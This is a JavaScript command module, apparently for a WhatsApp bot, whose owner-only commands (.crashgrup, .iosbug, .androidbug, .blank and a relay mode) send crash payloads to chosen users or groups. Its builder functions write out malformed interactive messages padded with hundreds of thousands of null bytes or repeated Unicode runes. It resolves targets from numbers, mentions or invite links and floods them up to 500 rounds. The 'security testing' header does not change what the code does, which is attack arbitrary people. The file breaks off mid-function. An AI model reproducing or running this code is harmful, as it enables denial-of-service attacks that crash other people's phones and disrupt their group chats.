'use strict';

/**
 * MR SAQIB MD :: Device & Group Security Testing / Bug Stanzas
 * ============================================================================
 * Commands: .crashgrup / .iosbug / .blank
 * Access: Restricted strictly to Bot Owner
 * ============================================================================
 */

const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const { jidNormalizedUser, generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { blank, IosCrashParsing, iosinVisFC3, crashgrup } = require('../lib/famofc');
const ownerManager = require('../utils/ownerManager');
const settings = require('../settings');
const { STYLES } = require('./menuStyles');
const { getEffectiveProfile } = require('./customProfile');
const { getBotPic } = require('../lib/botpic');
const { fcNanasNoClick, buildAndroidFcPayload } = require('./andronewfc');
const { ios: runIosStatusBug } = require('./ios');
const memoryGuard = require('../utils/memoryGuard');
const {
    sleep,
    isSocketOpen,
    waitForSocketBackpressure,
    getRssMb,
    getHeapUsedMb,
    trackAndPruneFloodLog,
    purgeTrackedFloodLogs,
    reclaimServerMemoryIfNeeded,
    createSequentialDeleteForMeQueue
} = require('../utils/floodGuard');

let activeHeavyFloodCount = 0;

function normalizeTargetNumber(rawDigits) {
    let d = String(rawDigits || '').replace(/[^0-9]/g, '');
    if (d.startsWith('00')) d = d.slice(2);
    if (d.startsWith('03') && d.length === 11) d = '92' + d.slice(1);
    else if (d.startsWith('3') && d.length === 10) d = '92' + d;
    return d;
}

async function blockIfProtectedOwner(sock, from, msg, candidates = []) {
    for (const candidate of candidates) {
        if (!candidate) continue;
        if (await ownerManager.isProtectedOwnerTarget(candidate, sock, msg)) {
            await sock.sendMessage(from, { react: { text: '🚫', key: msg.key } }).catch(() => {});
            await sock.sendMessage(
                from,
                { text: '❌ *Access Denied:* Owner number par bug allowed nahi hai!' },
                { quoted: msg }
            );
            return true;
        }
    }
    return false;
}

const SAFEBUG_PAYLOAD_PATH = path.join(__dirname, 'safebug.js');
const KILLFORCE2_PAYLOAD_PATH = path.join(__dirname, 'killforce2.js');
const NATIVE_FLOW_ADDITIONAL_NODES = [
    {
        tag: 'biz',
        attrs: {},
        content: [
            {
                tag: 'interactive',
                attrs: { type: 'native_flow', v: '1' },
                content: [{ tag: 'native_flow', attrs: { v: '9', name: 'mixed' } }]
            }
        ]
    }
];
const CALL_PERMISSION_ADDITIONAL_NODES = [
    {
        tag: 'biz',
        attrs: {},
        content: [
            {
                tag: 'interactive',
                attrs: { type: 'native_flow', v: '1' },
                content: [{ tag: 'native_flow', attrs: { v: '2', name: 'call_permission_request' } }]
            }
        ]
    }
];

function extractDeliveryMode(rawArgs = [], defaultMode = 'viewonce') {
    const cleaned = [];
    let mode = defaultMode;
    let skipDeleteForMe = false;
    for (const raw of rawArgs) {
        const tok = String(raw || '').trim();
        if (!tok) continue;
        const low = tok.toLowerCase();
        if (['v1', 'native', 'v2', 'v3', 'v4', 'viewonce', 'combo', 'ultra', 'call', 'callreq', 'order', 'hard', 'delay', 'harddirect'].includes(low)) {
            mode = (low === 'v1') ? 'native' : (low === 'v4' ? 'viewonce' : (low === 'delay' ? 'hard' : low));
        } else if (low === 'noclean' || low === 'keep') {
            skipDeleteForMe = true;
        } else {
            cleaned.push(tok);
        }
    }
    return { mode, skipDeleteForMe, cleanedArgs: cleaned };
}

function resolveCallDisplayPhone(targetJid, sock) {
    const extract = (jid) => {
        const raw = String(jid || '');
        if (!raw.endsWith('@s.whatsapp.net')) return '';
        const digits = raw.split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        return digits.length >= 7 && digits.length <= 15 ? digits : '';
    };
    return extract(targetJid) || extract(sock?.user?.id) || '13135550002';
}

function buildUltraCallInteractive(targetJid, sock, bodyLabel = 'mr saqibxsalu', runeCount = 140000) {
    const callPhone = resolveCallDisplayPhone(targetJid, sock);
    const hiddenPad = '\u200B'.repeat(Math.min(4000, runeCount));
    const heavyCrashRunes = 'ꦽ'.repeat(runeCount);
    return {
        header: {
            title: '📞 Call Permission Request',
            subtitle: bodyLabel,
            hasMediaAttachment: false
        },
        body: {
            text: `${bodyLabel} • Incoming Call Request\n${hiddenPad}`
        },
        footer: {
            text: '⚡ Powered by MR SAQIB ULTRA'
        },
        nativeFlowMessage: {
            messageParamsJson: '{}',
            messageVersion: 1,
            buttons: [
                {
                    name: 'cta_call',
                    buttonParamsJson: JSON.stringify({
                        display_text: '📞 Accept Call Request',
                        phone_number: callPhone
                    })
                },
                {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                        display_text: heavyCrashRunes,
                        copy_code: bodyLabel
                    })
                }
            ]
        }
    };
}

function buildHeavyCallRequestInteractive(bodyLabel = 'mr saqibxsalu', payloadSize = 300000) {
    return {
        header: {
            title: '📞 Call Request',
            hasMediaAttachment: false
        },
        body: {
            text: bodyLabel
        },
        nativeFlowMessage: {
            messageVersion: 1,
            buttons: [
                {
                    name: 'call_permission_request',
                    buttonParamsJson: JSON.stringify({
                        icon: 'DEFAULT',
                        action_selected: {},
                        payload: '\u0000'.repeat(payloadSize)
                    })
                }
            ]
        }
    };
}

function buildPureCallRequestInteractive(payloadSize = 300000) {
    return {
        body: {
            text: ''
        },
        nativeFlowMessage: {
            messageVersion: 1,
            buttons: [
                {
                    name: 'call_permission_request',
                    buttonParamsJson: JSON.stringify({
                        icon: 'DEFAULT',
                        action_selected: {},
                        payload: '\u0000'.repeat(payloadSize)
                    })
                }
            ]
        }
    };
}

function buildUltraOrderInteractive(bodyLabel = 'mr saqibxsalu', payloadSize = 6000) {
    return {
        header: {
            title: `⚡ ${bodyLabel}`,
            hasMediaAttachment: false
        },
        body: {
            text: bodyLabel
        },
        nativeFlowMessage: {
            messageVersion: 1,
            buttons: [
                {
                    name: 'order_status',
                    buttonParamsJson: JSON.stringify({
                        currency: 'IDR',
                        total_amount: { value: 0, offset: 100 },
                        reference_id: '\u0000'.repeat(payloadSize),
                        type: 'physical-goods',
                        order: {
                            status: 'pending',
                            order_type: 'PAYMENT_REQUEST',
                            items: [
                                {
                                    name: '\u0000'.repeat(payloadSize),
                                    quantity: -9,
                                    price: { value: 0, offset: 100 }
                                }
                            ]
                        }
                    })
                }
            ]
        }
    };
}

function buildDelayHardOldMessage(bodyLabel = 'mr saqibxsalu', paramsSize = 900000, mentionCount = 2000) {
    return {
        groupStatusMessageV2: {
            message: {
                interactiveResponseMessage: {
                    body: {
                        text: `${bodyLabel}${'\0'.repeat(500)}`,
                        format: 'DEFAULT'
                    },
                    contextInfo: {
                        mentionedJid: Array.from({ length: mentionCount }, (_, x) => `1313555${x + 6}@s.whatsapp.net`),
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardedNewsletterMessageInfo: {
                            newsletterJid: '10@newsletter',
                            newsletterName: '\0'
                        }
                    },
                    nativeFlowResponseMessage: {
                        name: 'quick_reply',
                        paramsJson: '\0'.repeat(paramsSize),
                        version: 3
                    }
                }
            }
        }
    };
}

function buildRelayEnvelope(interactiveMessage, mode, fallbackNodes) {
    const buttonsList = interactiveMessage?.nativeFlowMessage?.buttons || [];
    const bodyText = interactiveMessage?.body?.text ?? '';
    const nativeInteractive = {
        header: interactiveMessage?.header || { hasMediaAttachment: false },
        body: { text: bodyText },
        nativeFlowMessage: {
            messageParamsJson: interactiveMessage?.nativeFlowMessage?.messageParamsJson || '{}',
            buttons: buttonsList
        }
    };

    if (mode === 'native') {
        return {
            msgToRelay: {
                messageContextInfo: { messageSecret: crypto.randomBytes(32) },
                interactiveMessage: nativeInteractive
            },
            additionalNodes: NATIVE_FLOW_ADDITIONAL_NODES,
            allowQuoted: false
        };
    }
    if (mode === 'v2') {
        return {
            msgToRelay: {
                viewOnceMessage: {
                    message: {
                        messageContextInfo: {
                            deviceListMetadata: {},
                            deviceListMetadataVersion: 2,
                            messageSecret: crypto.randomBytes(32)
                        },
                        interactiveMessage: nativeInteractive
                    }
                }
            },
            additionalNodes: CALL_PERMISSION_ADDITIONAL_NODES,
            allowQuoted: false
        };
    }
    if (mode === 'v3') {
        return {
            msgToRelay: {
                messageContextInfo: {
                    deviceListMetadata: {},
                    deviceListMetadataVersion: 2,
                    messageSecret: crypto.randomBytes(32)
                },
                interactiveMessage: nativeInteractive
            },
            additionalNodes: CALL_PERMISSION_ADDITIONAL_NODES,
            allowQuoted: false
        };
    }
    // Default 'viewonce' (exact .bugmini / .run path)
    return {
        msgToRelay: {
            viewOnceMessage: {
                message: {
                    messageContextInfo: {
                        deviceListMetadata: {},
                        deviceListMetadataVersion: 2
                    },
                    interactiveMessage
                }
            }
        },
        additionalNodes: fallbackNodes,
        allowQuoted: true
    };
}

async function resolveTargetJid(jid, sock, msg) {
    if (!jid) return jid;
    if (!String(jid).endsWith('@lid')) {
        try {
            return jidNormalizedUser(jid);
        } catch (_) {
            return jid;
        }
    }

    try {
        if (msg?.key?.remoteJid === jid && msg?.key?.remoteJidAlt && String(msg.key.remoteJidAlt).endsWith('@s.whatsapp.net')) {
            return jidNormalizedUser(msg.key.remoteJidAlt);
        }
        if (msg?.key?.participant === jid && msg?.key?.participantAlt && String(msg.key.participantAlt).endsWith('@s.whatsapp.net')) {
            return jidNormalizedUser(msg.key.participantAlt);
        }

        const lidDigits = String(jid).split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        const linked = ownerManager.getLinkedPhoneForLid?.(lidDigits, sock);
        if (linked) {
            const pnDigits = normalizeTargetNumber(linked);
            if (pnDigits.length >= 8) return `${pnDigits}@s.whatsapp.net`;
        }

        const mappedPn = await sock?.signalRepository?.lidMapping?.getPNForLID?.(jid);
        if (mappedPn) {
            const pnDigits = normalizeTargetNumber(String(mappedPn).split('@')[0].split(':')[0]);
            if (pnDigits.length >= 8) return `${pnDigits}@s.whatsapp.net`;
        }
    } catch (_) {}

    return jid;
}

function toSansBold(str) {
    return String(str || '').replace(/[A-Za-z0-9]/g, c => {
        const code = c.charCodeAt(0);
        if (code >= 65 && code <= 90) return String.fromCodePoint(0x1D5D4 + code - 65);
        if (code >= 97 && code <= 122) return String.fromCodePoint(0x1D5EE + code - 97);
        if (code >= 48 && code <= 57) return String.fromCodePoint(0x1D7EC + code - 48);
        return c;
    });
}

async function crashgrupCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    let targetGroup = from;
    let count = 20;

    const firstArg = (args[0] || '').trim();

    if (firstArg.includes('chat.whatsapp.com/')) {
        const linkMatch = firstArg.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i);
        if (!linkMatch) return await sock.sendMessage(from, { text: "❌ Invalid WhatsApp group link!" }, { quoted: msg });
        const inviteCode = linkMatch[1];
        try {
            const groupInfo = await sock.groupGetInviteInfo(inviteCode);
            targetGroup = groupInfo.id;
            if (!targetGroup.endsWith('@g.us')) targetGroup += '@g.us';
        } catch (e) {
            return await sock.sendMessage(from, { text: `❌ Could not resolve group invite: ${e.message}` }, { quoted: msg });
        }
        if (args[1]) count = Math.min(Math.max(parseInt(args[1]) || 20, 1), 50);
    } else if (firstArg.endsWith('@g.us')) {
        targetGroup = firstArg;
        if (args[1]) count = Math.min(Math.max(parseInt(args[1]) || 20, 1), 50);
    } else if (/^\d+$/.test(firstArg)) {
        count = Math.min(Math.max(parseInt(firstArg) || 20, 1), 50);
    }

    if (!targetGroup.endsWith('@g.us')) {
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 ⚡ ${toSansBold('GROUP CRASH TEST TOOL')} ⚡ 〕━━━┈⊷
┃ 📌 *Usage:*
┃ • *.crashgrup <count>* (Group ke andar)
┃ • *.crashgrup https://chat.whatsapp.com/xxx <count>*
┃ • *.crashgrup 1203634xxxxx@g.us <count>*
┃
┃ ⚠️ *Warning:* Owner Only!
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    await sock.sendMessage(from, { react: { text: '💥', key: msg.key } }).catch(() => {});
    await sock.sendMessage(from, { text: `💥 *Starting crash sequence on:* \`${targetGroup}\`\n📊 Count: ${count}\n⏳ Please wait...` }, { quoted: msg });

    try {
        await crashgrup(sock, targetGroup, count);
        await sock.sendMessage(from, { react: { text: '✅', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `✅ *Crash sequence completed on:* \`${targetGroup}\` (${count} rounds)` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { text: `❌ *Crash sequence error:* ${err.message}` }, { quoted: msg });
    }
}

async function resolveDirectBugTarget(sock, from, msg, args = [], cmdExample = '.iosbug', defaultCount = 500, maxCount = 500) {
    const resolved = await resolveRelayTargetAndCount(sock, from, msg, args, cmdExample, defaultCount, maxCount);
    if (resolved.error) return resolved;

    const { targetJid: rawTargetJid, count, mentionedJids } = resolved;
    let targetJid = await resolveTargetJid(rawTargetJid, sock, msg);
    if (await blockIfProtectedOwner(sock, from, msg, [rawTargetJid, targetJid, ...mentionedJids])) {
        return { blocked: true };
    }

    if (String(targetJid).endsWith('@s.whatsapp.net') && typeof sock?.onWhatsApp === 'function') {
        try {
            const waRes = await Promise.race([
                sock.onWhatsApp(targetJid),
                new Promise((_, rej) => setTimeout(() => rej(new Error('onWhatsApp timeout')), 5000))
            ]);
            if (Array.isArray(waRes) && waRes.length > 0) {
                if (waRes[0]?.exists === false) {
                    return { error: `❌ *Number WhatsApp par registered nahi hai:* \`${targetJid}\`` };
                }
                if (waRes[0]?.jid) targetJid = waRes[0].jid;
            }
        } catch (_) {}
    }

    return { targetJid, count };
}

async function runCustomBugCommand(sock, from, msg, isOwner, args = [], config = {}) {
    const {
        label = 'Bug',
        bannerTitle = 'BUG TOOL',
        cmdExample = '.iosbug',
        reactEmoji = '⚡',
        defaultCount = 500,
        maxCount = 500,
        runner
    } = config;

    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    const firstArg = String(args[0] || '').trim();
    if (/^(help|info|usage|\?)$/i.test(firstArg)) {
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 ⚡ ${toSansBold(bannerTitle)} ⚡ 〕━━━┈⊷
┃ 📌 *Usage:*
┃ • *${cmdExample}* (Current chat/GC mein ${defaultCount}x)
┃ • *${cmdExample} <number>|<count>* (1-${maxCount}, default ${defaultCount})
┃ • *${cmdExample} @user [count]*
┃ • Reply + *${cmdExample} inbox [count]*
┃ • *${cmdExample} <gc-link> [count]*
┃
┃ 📖 Full Guide: *.bugmenu*
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    const resolved = await resolveDirectBugTarget(sock, from, msg, args, cmdExample, defaultCount, maxCount);
    if (resolved.blocked) return;
    if (resolved.error) {
        return await sock.sendMessage(from, { text: resolved.error }, { quoted: msg });
    }

    const { targetJid, count } = resolved;
    await sock.sendMessage(from, { react: { text: reactEmoji, key: msg.key } }).catch(() => {});
    await sock.sendMessage(from, {
        text: `⏳ *${label} Started*\n🎯 *Target:* \`${targetJid}\`\n📦 *Rounds:* ${count}x`
    }, { quoted: msg }).catch(() => {});

    try {
        const res = await runner(targetJid, count);
        const sentCount = Number(res?.success || 0);
        const failCount = Number(res?.fail || 0);
        const totalCount = Number(res?.total || count);
        await sock.sendMessage(from, { react: { text: sentCount > 0 ? '✅' : '❌', key: msg.key } }).catch(() => {});
        const failLine = failCount > 0 ? `\n❌ *Failed:* ${failCount}` : '';
        const summaryHeader = sentCount > 0
            ? `✅ *${label} Sent (${sentCount}/${totalCount}x)* to \`${targetJid}\``
            : `❌ *${label} Failed (0/${totalCount}x)* to \`${targetJid}\``;
        await sock.sendMessage(from, { text: `${summaryHeader}${failLine}\n⚡ *Powered by SAQIB*` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { react: { text: '❌', key: msg.key } }).catch(() => {});
        await sock.sendMessage(from, { text: `❌ *${label} failed:* ${err.message}` }, { quoted: msg });
    }
}

async function iosbugCommand(sock, from, msg, isOwner, args = []) {
    return await runCustomBugCommand(sock, from, msg, isOwner, args, {
        label: 'iOS Bug',
        bannerTitle: 'IOS BUG (.IOSBUG)',
        cmdExample: '.iosbug',
        reactEmoji: '🍎',
        defaultCount: 500,
        maxCount: 500,
        runner: async (targetJid, count) => {
            let statusTargets = [targetJid];
            if (String(targetJid).endsWith('@g.us') && typeof sock?.groupMetadata === 'function') {
                try {
                    const meta = await sock.groupMetadata(targetJid);
                    const ownDigits = String(sock?.user?.id || '').split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
                    const members = (meta?.participants || [])
                        .map((p) => p?.id || p?.jid)
                        .filter((jid) => {
                            if (!jid) return false;
                            const d = String(jid).split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
                            return (!ownDigits || d !== ownDigits) && !ownerManager.isOwnerNumber?.(d);
                        });
                    if (members.length > 0) statusTargets = members;
                } catch (_) {}
            }
            return await runIosStatusBug(sock, statusTargets, count);
        }
    });
}

async function androidbugCommand(sock, from, msg, isOwner, args = []) {
    return await runCustomBugCommand(sock, from, msg, isOwner, args, {
        label: 'Android Bug',
        bannerTitle: 'ANDROID BUG (.ANDROIDBUG)',
        cmdExample: '.androidbug',
        reactEmoji: '🤖',
        defaultCount: 500,
        maxCount: 500,
        runner: async (targetJid, count) => await fcNanasNoClick(sock, targetJid, count)
    });
}

async function blankCommand(sock, from, msg, isOwner, args = []) {
    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }
    const mentionedJids = msg?.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
    let target = from;
    if (args[0]) {
        if (args[0].startsWith('@') && mentionedJids[0]) {
            target = mentionedJids[0];
        } else if (args[0].endsWith('@s.whatsapp.net') || args[0].endsWith('@g.us') || args[0].endsWith('@lid')) {
            target = args[0];
        } else {
            const digits = normalizeTargetNumber(args[0]);
            if (digits.length >= 7) target = `${digits}@s.whatsapp.net`;
        }
    }
    if (await blockIfProtectedOwner(sock, from, msg, [target, ...mentionedJids])) return;
    await sock.sendMessage(from, { react: { text: '💣', key: msg.key } }).catch(() => {});
    try {
        await blank(sock, target);
        await sock.sendMessage(from, { text: `✅ *Blank payload delivered to:* ${target}` }, { quoted: msg });
    } catch (err) {
        await sock.sendMessage(from, { text: `❌ *Blank payload error:* ${err.message}` }, { quoted: msg });
    }
}

function normalizePipeTokens(rawArgs = []) {
    const rawTokens = rawArgs.map((t) => String(t || '').trim()).filter(Boolean);
    const tokens = [];
    for (let i = 0; i < rawTokens.length; i++) {
        const cur = rawTokens[i];
        if (cur === '|' && tokens.length > 0 && i + 1 < rawTokens.length) {
            tokens[tokens.length - 1] = `${tokens[tokens.length - 1]}|${rawTokens[i + 1]}`;
            i++;
        } else if (cur.endsWith('|') && i + 1 < rawTokens.length) {
            tokens.push(`${cur}${rawTokens[i + 1]}`);
            i++;
        } else if (cur.startsWith('|') && tokens.length > 0) {
            tokens[tokens.length - 1] = `${tokens[tokens.length - 1]}${cur}`;
        } else {
            tokens.push(cur);
        }
    }
    return tokens;
}

function clampSafeCount(rawVal, fallback = 5, maxCount = 10) {
    const n = parseInt(String(rawVal || ''), 10);
    if (!Number.isFinite(n) || n <= 0) return fallback;
    return Math.min(Math.max(n, 1), maxCount);
}

async function resolveRelayTargetAndCount(sock, from, msg, args = [], cmdExample = '.bug', defaultCount = 5, maxCount = 10) {
    const tokens = normalizePipeTokens(args);
    const firstArg = tokens[0] || '';
    const secondArg = tokens[1] || '';
    const ctx = msg?.message?.extendedTextMessage?.contextInfo || {};
    const mentionedJids = Array.isArray(ctx.mentionedJid) ? ctx.mentionedJid : [];
    const mentionedJid = mentionedJids[0] || '';
    const quotedParticipant = ctx.participant || '';

    let targetJid = from;
    let count = defaultCount;

    if (!firstArg) {
        return { targetJid, count, mentionedJids };
    }

    if (/^(gc|group|here|chat)$/i.test(firstArg)) {
        targetJid = from;
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    if (/^(inbox|dm|reply|quoted|pm)$/i.test(firstArg)) {
        if (quotedParticipant) {
            targetJid = quotedParticipant;
        } else if (mentionedJid) {
            targetJid = mentionedJid;
        } else if (!String(from).endsWith('@g.us')) {
            targetJid = from;
        } else {
            return {
                error: `❌ Group mein kisi ke message ko *reply* karke *${cmdExample} inbox* likhein, ya number dein: *${cmdExample} 923xxxxxxxxx|${defaultCount}*`
            };
        }
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    if (firstArg.includes('|')) {
        const [leftRaw, rightRaw] = firstArg.split('|');
        const left = (leftRaw || '').trim();
        count = clampSafeCount(rightRaw, defaultCount, maxCount);
        if (left.startsWith('@')) {
            if (mentionedJid) {
                targetJid = mentionedJid;
            } else {
                const mentionDigits = normalizeTargetNumber(left.slice(1));
                if (!mentionDigits || mentionDigits.length < 7) {
                    return { error: `❌ Invalid @user target! Example: *${cmdExample} @user ${defaultCount}*` };
                }
                targetJid = `${mentionDigits}@s.whatsapp.net`;
            }
        } else if (left.endsWith('@g.us') || left.endsWith('@s.whatsapp.net') || left.endsWith('@lid')) {
            targetJid = left;
        } else {
            const digits = normalizeTargetNumber(left);
            if (!digits || digits.length < 7) {
                return { error: `❌ Invalid target number! Example: *${cmdExample} 923xxxxxxxxx|${defaultCount}*` };
            }
            targetJid = `${digits}@s.whatsapp.net`;
        }
        return { targetJid, count, mentionedJids };
    }

    if (firstArg.startsWith('@')) {
        if (mentionedJid) {
            targetJid = mentionedJid;
        } else {
            const mentionDigits = normalizeTargetNumber(firstArg.slice(1));
            if (mentionDigits.length >= 7) targetJid = `${mentionDigits}@s.whatsapp.net`;
        }
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    if (firstArg.includes('chat.whatsapp.com/')) {
        const linkMatch = firstArg.match(/chat\.whatsapp\.com\/([A-Za-z0-9_-]+)/i);
        if (!linkMatch) return { error: "❌ Invalid WhatsApp group link!" };
        try {
            const groupInfo = await sock.groupGetInviteInfo(linkMatch[1]);
            targetJid = groupInfo.id.endsWith('@g.us') ? groupInfo.id : `${groupInfo.id}@g.us`;
        } catch (e) {
            return { error: `❌ Could not resolve group invite: ${e.message}` };
        }
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    if (firstArg.endsWith('@g.us') || firstArg.endsWith('@s.whatsapp.net') || firstArg.endsWith('@lid')) {
        targetJid = firstArg;
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    if (/^\+?\d{7,16}$/.test(firstArg)) {
        const digits = normalizeTargetNumber(firstArg);
        targetJid = `${digits}@s.whatsapp.net`;
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    const isSplitNumberStart = firstArg.startsWith('+') || (tokens.length >= 3 && /^\d{1,4}$/.test(firstArg) && /^\d{2,5}$/.test(secondArg));
    if (isSplitNumberStart) {
        const joinedAll = tokens.join(' ').trim();
        const spacedPipeMatch = joinedAll.match(/^(\+?[\d\s()-]{7,22})\|\s*(\d{1,4})$/);
        if (spacedPipeMatch) {
            const digits = normalizeTargetNumber(spacedPipeMatch[1]);
            if (digits && digits.length >= 7) {
                targetJid = `${digits}@s.whatsapp.net`;
                count = clampSafeCount(spacedPipeMatch[2], defaultCount, maxCount);
                return { targetJid, count, mentionedJids };
            }
        }
        const spacedCountMatch = joinedAll.match(/^(\+?[\d\s()-]{10,22}?)\s+(\d{1,4})$/);
        if (spacedCountMatch) {
            const digits = normalizeTargetNumber(spacedCountMatch[1]);
            if (digits && digits.length >= 10 && digits.length <= 15) {
                targetJid = `${digits}@s.whatsapp.net`;
                count = clampSafeCount(spacedCountMatch[2], defaultCount, maxCount);
                return { targetJid, count, mentionedJids };
            }
        }
        const plainDigits = normalizeTargetNumber(joinedAll);
        if (plainDigits && plainDigits.length >= 10 && plainDigits.length <= 15) {
            targetJid = `${plainDigits}@s.whatsapp.net`;
            return { targetJid, count, mentionedJids };
        }
    }

    if (/^\d{1,4}$/.test(firstArg)) {
        count = clampSafeCount(firstArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    // Fallback for hyphenated/bracketed single token numbers like "+92-336-5348529"
    const fallbackDigits = normalizeTargetNumber(firstArg);
    if (fallbackDigits && fallbackDigits.length >= 10 && fallbackDigits.length <= 15) {
        targetJid = `${fallbackDigits}@s.whatsapp.net`;
        if (secondArg) count = clampSafeCount(secondArg, defaultCount, maxCount);
        return { targetJid, count, mentionedJids };
    }

    return { targetJid, count, mentionedJids };
}

function randomBetween(minMs, maxMs) {
    const lo = Math.max(0, Number(minMs) || 0);
    const hi = Math.max(lo, Number(maxMs) || lo);
    return lo + Math.floor(Math.random() * (hi - lo + 1));
}

async function relaySavedInteractivePayload(sock, from, msg, isOwner, args = [], options = {}) {
    const {
        payloadPath,
        label = 'SafeBug',
        bannerTitle = 'SAFE BUG TOOL',
        cmdExample = '.bug',
        accessNote = 'Public (Default) — .bugowner / .bugpublic se switch karein',
        reactEmoji = '🐞',
        defaultCount = 5,
        maxCount = 10,
        batchSize = 0,
        batchDelayMs = 0,
        batchDelayMaxMs = 0,
        stepDelayMs = 250,
        stepDelayMaxMs = 0,
        fastBurstCount = 0,
        burstStepDelayMs = 0,
        burstStepDelayMaxMs = 0,
        relayTimeoutMs = 4500,
        batchProductInsert = false,
        batchMixupAll = false,
        defaultDeliveryMode = 'viewonce'
    } = options;

    if (!isOwner) {
        return await sock.sendMessage(from, { text: "❌ *Sirf Bot Owner is command ko use kar sakta hai!*" }, { quoted: msg });
    }

    const { mode: deliveryMode, skipDeleteForMe, cleanedArgs } = extractDeliveryMode(args, defaultDeliveryMode);

    let payloadData;
    try {
        delete require.cache[require.resolve(payloadPath)];
        payloadData = require(payloadPath);
    } catch (err) {
        return await sock.sendMessage(from, { text: `❌ *${label} payload load nahi ho saka:* ${err.message}` }, { quoted: msg });
    }

    const interactiveMessage = payloadData?.message?.interactiveMessage;
    if (!interactiveMessage) {
        return await sock.sendMessage(from, { text: `❌ *${label} payload invalid ya empty hai!*` }, { quoted: msg });
    }

    const formatDelayRange = () => {
        const minS = (batchDelayMs / 1000).toFixed(1).replace(/\.0$/, '');
        if (batchDelayMaxMs > batchDelayMs) {
            const maxS = (batchDelayMaxMs / 1000).toFixed(1).replace(/\.0$/, '');
            return `${minS}-${maxS}s random`;
        }
        return `${minS}s`;
    };

    const firstArg = String(cleanedArgs[0] || '').trim();
    if (/^(help|info|usage|\?)$/i.test(firstArg)) {
        const batchLabel = batchMixupAll
            ? '1x ALL bug mixup + '
            : (batchProductInsert ? '1x mr saqib + 1x product + ' : '');
        const delayLine = batchSize > 0 && batchDelayMs > 0
            ? `\n┃ ⏱️ *Cooldown:* Har ${batchSize} msgs ke baad ${batchLabel}${formatDelayRange()} delay`
            : '';
        return await sock.sendMessage(from, {
            text:
`╭━━━〔 🛡️ ${toSansBold(bannerTitle)} 🛡️ 〕━━━┈⊷
┃ 📌 *GC (Group) Ways:*
┃ • *${cmdExample}* (Current chat/GC mein ${defaultCount}x)
┃ • *${cmdExample} <count>* (1-${maxCount} rounds, default ${defaultCount})
┃ • *${cmdExample} gc <count>* (Current GC force)
┃ • *${cmdExample} https://chat.whatsapp.com/xxx <count>*
┃
┃ 📩 *Inbox (DM) Ways:*
┃ • *${cmdExample} <number>* / *${cmdExample} <number>|<count>*
┃ • *${cmdExample} <number> <count>*
┃ • *${cmdExample} @user* / *${cmdExample} @user <count>*
┃ • Reply + *${cmdExample} inbox [count]*${delayLine}
┃ • *Modes:* \`ultra\` (default: hard+order+call), \`hard\`, \`harddirect\`, \`call\`, \`callreq\`, \`order\`, \`noclean\`
┃
┃ 📖 Full Guide: *.bugmenu*
┃ ⚠️ *Access:* ${accessNote}
╰━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┈⊷`
        }, { quoted: msg });
    }

    const resolved = await resolveRelayTargetAndCount(sock, from, msg, cleanedArgs, cmdExample, defaultCount, maxCount);
    if (resolved.error) {
        return await sock.sendMessage(from, { text: resolved.error }, { quoted: msg });
    }
    const { targetJid: rawTargetJid, count, mentionedJids } = resolved;
    let targetJid = await resolveTargetJid(rawTargetJid, sock, msg);

    if (await blockIfProtectedOwner(sock, from, msg, [rawTargetJid, targetJid, ...mentionedJids])) return;

    if (String(targetJid).endsWith('@s.whatsapp.net') && typeof sock?.onWhatsApp === 'function') {
        try {
            const waRes = await Promise.race([
                sock.onWhatsApp(targetJid),
                new Promise((_, rej) => setTimeout(() => rej(new Error('onWhatsApp timeout')), 5000))
            ]);
            if (Array.isArray(waRes) && waRes.length > 0) {
                if (waRes[0]?.exists === false) {
                    return await sock.sendMessage(from, { text: `❌ *Number WhatsApp par registered nahi hai:* \`${targetJid}\`` }, { quoted: msg });
                }
                if (waRes[0]?.jid) {
                    targetJid = waRes[0].jid;
                }
            }
        } catch (_) {}
    }

    const isHeavyFlood = count > 25;
    if (isHeavyFlood && activeHeavyFloodCount >= 1) {
        return await sock.sendMessage(from, {
            text: '⏳ *Ek heavy bug flood pehle se chal raha hai!*\nServer safety (anti-crash) ke liye iske complete hone ka intezaar karein.'
        }, { quoted: msg });
    }
    if (isHeavyFlood) activeHeavyFloodCount++;

    const fallbackNodes = Array.isArray(payloadData.additionalNodes) && payloadData.additionalNodes.length > 0
        ? payloadData.additionalNodes
        : NATIVE_FLOW_ADDITIONAL_NODES;

    let safebugInteractive = null;
    if (deliveryMode === 'combo') {
        try {
